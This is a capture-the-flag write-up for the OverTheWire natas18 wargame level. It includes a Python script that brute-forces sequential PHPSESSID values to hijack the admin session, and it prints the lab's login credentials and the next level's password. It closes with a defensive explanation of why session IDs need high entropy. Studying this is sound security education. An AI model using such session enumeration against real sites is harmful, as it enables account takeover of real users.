INSTRUCTION:

http://natas18.natas.labs.overthewire.org
username: natas18   password: xvKIqDjy4OPv7wCRgDlmj0pFsCsDjhdP
A login form, but the goal is to become the ADMIN. "View sourcecode" available. Goal: natas19 password.

SOLUTION:

source: the app keeps you logged in with a PHP session, and the session id is just a plain integer. the relevant bits:
  $maxid = 640;
  ... it creates a session, and if($_SESSION['admin']==1) it shows the natas19 password.
crucially the session ids run from 1 to 640, and one of them belongs to the already-logged-in admin. so i dont need to break auth, i just try every PHPSESSID and find the admin one.

i brute force the cookie PHPSESSID over 1..640 and look for the page that doesn't say "you are logged in as a regular user":

  import requests
  from requests.auth import HTTPBasicAuth
  for i in range(1,641):
      r=requests.get("http://natas18.natas.labs.overthewire.org/index.php",
                     auth=HTTPBasicAuth("natas18","xvKIqDjy4OPv7wCRgDlmj0pFsCsDjhdP"),
                     cookies={"PHPSESSID":str(i)})
      if "regular user" not in r.text:
          print(i); print(r.text); break

one of those ids returns the admin page with:
4IwIrekcuZlA9OsjOkoUtwU6lhokCPYs

password for natas19:
4IwIrekcuZlA9OsjOkoUtwU6lhokCPYs

KNOWLEDGE:

session ids must be long, random and unpredictable. here they were small sequential integers (1..640), so the whole keyspace is tiny and guessable, i just walked every value and hijacked the admin's session (session prediction / brute force). a real PHPSESSID is a long high-entropy string precisely so you can't enumerate it. also note: authorization ("am i admin") was tied only to holding a session id, with no other check, so stealing/guessing the id = full takeover.
